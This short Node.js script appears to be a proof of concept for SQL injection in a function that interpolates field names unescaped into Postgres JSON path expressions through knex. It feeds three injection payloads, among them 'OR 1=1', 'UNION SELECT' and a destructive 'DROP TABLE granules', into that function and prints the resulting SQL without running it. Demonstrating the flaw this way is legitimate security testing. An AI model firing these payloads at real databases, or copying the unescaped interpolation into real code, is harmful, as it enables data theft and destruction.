const knex = require('knex')({ client: 'pg' });

function buildJsonQueryExpression(fullFieldName) {
  const normalizedFieldName = fullFieldName === 'error.Error.keyword'
    ? 'error.Error' : fullFieldName;
  const [column, ...pathParts] = normalizedFieldName.split('.');

  return `${column}${pathParts
    .map((p, i) => (i === pathParts.length - 1 ? ` ->> '${p}'` : ` -> '${p}'`))
    .join('')}`;
}

const payloads = [
  "error.Error') OR 1=1 --",
  "error.Error') UNION SELECT 1,2,3 --",
  "error.Error')); DROP TABLE granules; --",
];

for (const name of payloads) {
  const expr = buildJsonQueryExpression(name);
  const raw = knex.raw(`(${expr}) = ?`, ['x']);
  const built = raw.toSQL();
  console.log('=== PAYLOAD ===');
  console.log(name);
  console.log('=== GENERATED SQL ===');
  console.log(built.sql);
  console.log('=== BINDINGS ===');
  console.log(built.bindings);
  console.log('');
}
